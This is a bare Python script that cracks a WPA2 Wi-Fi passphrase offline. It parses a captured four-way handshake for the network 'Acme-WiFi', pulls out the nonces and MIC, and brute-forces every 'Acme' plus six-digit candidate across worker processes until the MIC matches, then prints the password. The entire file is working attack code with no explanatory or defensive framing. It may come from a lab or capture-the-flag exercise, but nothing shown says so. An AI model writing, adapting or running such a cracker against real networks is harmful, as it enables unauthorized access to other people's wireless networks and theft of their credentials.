import hashlib, hmac, struct
from multiprocessing import Pool

PCAP = 'capture-3.pcap'
SSID = b'Acme-WiFi'
AP   = bytes.fromhex('001a1ec6fb56')
STA  = bytes.fromhex('f01898c0a4ef')

def iter_dot11(path):
    d = open(path, 'rb').read(); off = 24
    while off + 16 <= len(d):
        incl = struct.unpack('<IIII', d[off:off+16])[2]; off += 16
        pkt = d[off:off+incl]; off += incl
        if len(pkt) >= 4:
            yield pkt[struct.unpack('<H', pkt[2:4])[0]:]

def eapol_key(f):
    if len(f) < 2 or ((f[0] >> 2) & 3) != 2:
        return None
    subtype = (f[0] >> 4) & 0xf
    hdr = 24 + (2 if subtype & 0x8 else 0)
    p = f[hdr:]
    if p[:6] != b'\xaa\xaa\x03\x00\x00\x00' or p[6:8] != b'\x88\x8e':
        return None
    x = p[8:]
    ln = struct.unpack('>H', x[2:4])[0]
    body = x[4:4+ln]
    ki = struct.unpack('>H', body[1:3])[0]
    nonce = body[13:45]; mic = body[77:93]
    full = bytearray(x[:4+ln]); full[81:97] = b'\x00' * 16
    return ki, f[4:10], f[10:16], nonce, mic, bytes(full)

anonce = snonce = mic_target = eapol_m2 = None
for f in iter_dot11(PCAP):
    k = eapol_key(f)
    if not k:
        continue
    ki, a1, a2, nonce, mic, full = k
    if a2 == AP and a1 == STA and (ki & 0x080) and not (ki & 0x100):
        anonce = nonce
    elif a2 == STA and a1 == AP and (ki & 0x100) and not (ki & 0x200) and (ki & 0x008):
        snonce, mic_target, eapol_m2 = nonce, mic, full

B = min(AP, STA) + max(AP, STA) + min(anonce, snonce) + max(anonce, snonce)

def kck(pmk):
    r = b''; i = 0
    while len(r) < 16:
        r += hmac.new(pmk, b"Pairwise key expansion" + b'\x00' + B + bytes([i]), hashlib.sha1).digest(); i += 1
    return r[:16]

BATCH = 2000
def scan(start):
    for n in range(start, start + BATCH):
        pw = b'Acme%06d' % n
        pmk = hashlib.pbkdf2_hmac('sha1', pw, SSID, 4096, 32)
        if hmac.new(kck(pmk), eapol_m2, hashlib.sha1).digest()[:16] == mic_target:
            return n
    return None

if __name__ == '__main__':
    with Pool() as pool:
        for res in pool.imap(scan, range(0, 1000000, BATCH)):
            if res is not None:
                print('Acme%06d' % res); pool.terminate(); break
